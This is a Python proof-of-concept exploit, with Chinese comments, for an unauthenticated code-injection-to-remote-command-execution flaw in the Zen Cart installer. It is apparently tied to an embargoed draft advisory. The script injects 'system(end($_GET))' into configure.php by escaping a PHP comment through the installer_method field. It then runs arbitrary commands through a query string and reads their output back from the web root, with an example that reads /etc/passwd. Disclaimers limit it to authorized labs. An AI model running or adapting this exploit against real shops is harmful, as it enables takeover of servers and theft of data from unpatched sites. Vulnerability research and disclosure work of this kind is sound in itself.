#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Zen Cart <= v2.2.2 - zc_install 未授权代码注入 → 远程命令执行 PoC
================================================================
GHSA-gxxr-8fgm-3fg9 (draft) — **保密状态：Zen Cart 2.2.3 / advisory 发布前禁止分发**
仅供自有/授权环境复现验证，禁止对未授权系统使用。

原理（详见报告）：
  1) 匿名 POST /zc_install/index.php?main_page=admin_setup 触发
     zcConfigureFileWriter($_POST)，把 POST 值经 str_replace 原样写入
     includes/configure.php。
  2) zen_sanitize_request() 的 addslashes 封死引号逃逸，但 installer_method
     占位符位于文件头 PHP /* */ 注释内，闭合符 "*/" 不受转义影响：
         installer_method = X*/ system(end($_GET)); /*x
     写入后文件头变成： * File Built by X*/ system(end($_GET)); /*x ...
     —— 转义出注释，注入可执行 PHP。
  3) 任意页面加载 configure.php 且 URL 带查询串时，system(end($_GET))
     以 web 服务身份执行查询串里的命令（两段式：命令重定向到 web 根下的
     文件，再 GET 回读输出）。

用法：
    python poc_zc_install_rce.py --base http://127.0.0.1:20003 --cmd whoami
    python poc_zc_install_rce.py --base http://127.0.0.1:20003 --cmd "cat /etc/passwd"
"""
import argparse
import sys
import time
import urllib.parse

try:
    import requests
except ImportError:
    sys.exit("pip install requests")

UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0 Safari/537.36"


def inject(base: str, db_host: str) -> None:
    """把 system(end($_GET)) 写进 includes/configure.php 文件头注释。"""
    url = f"{base}/zc_install/index.php"
    params = {"main_page": "admin_setup"}
    data = {
        "installer_method": "X*/ system(end($_GET)); /*x",
        "http_server_catalog": base,
        "physical_path": "/var/www/html",
        "db_type": "mysql",
        "db_host": db_host,
        "db_user": "zencart",
        "db_password": "zcdb_4k2",
        "db_name": "zencart",
        "adminDir": "sPell-oqm-sTeep",
        "changedDir": "false",
    }
    r = requests.post(url, params=params, data=data, headers={"User-Agent": UA},
                      timeout=30, verify=False)
    print(f"[*] injection POST /zc_install/index.php?main_page=admin_setup -> HTTP {r.status_code}")


def trigger(base: str, cmd: str) -> str:
    """任意页面 + 查询串触发 system(end($_GET))，输出重定向到 web 根再回读。"""
    marker = f"poc-out-{int(time.time())}.txt"
    out_path = f"/var/www/html/{marker}"
    wrapped = f"{cmd}>{out_path}"
    r = requests.get(f"{base}/index.php", params={"zz": wrapped},
                     headers={"User-Agent": UA}, timeout=30, verify=False)
    encoded = urllib.parse.quote(wrapped)
    print(f"[*] trigger GET /index.php?zz={encoded} -> HTTP {r.status_code}")
    time.sleep(1)
    r2 = requests.get(f"{base}/{marker}", headers={"User-Agent": UA}, timeout=30, verify=False)
    print(f"[*] readback GET /{marker} -> HTTP {r2.status_code}")
    if r2.status_code == 200:
        return r2.text
    return "[!] 回读失败：目标可能未注入成功、web 根路径不同或无写权限"


def main():
    ap = argparse.ArgumentParser(description="Zen Cart zc_install code injection RCE PoC (authorized labs only)")
    ap.add_argument("--base", required=True, help="目标基址，如 http://127.0.0.1:20003")
    ap.add_argument("--cmd", default="whoami", help="要执行的命令（默认 whoami）")
    ap.add_argument("--db-host", default="db", help="安装表单里的 DB_HOST（按目标安装参数填）")
    ap.add_argument("--physical-path", default="/var/www/html", help="目标 web 根物理路径")
    args = ap.parse_args()
    base = args.base.rstrip("/")

    inject(base, args.db_host)
    inject_params_note = ("[*] 若目标安装参数不同，请调整 --physical-path/--db-host 与脚本内 db_* 字段，"
                          "写入会真实改写目标配置文件（自建环境使用）")
    print(inject_params_note)
    print(f"[*] cmd = {args.cmd}")
    out = trigger(base, args.cmd)
    print("=" * 60)
    print(out)


if __name__ == "__main__":
    main()
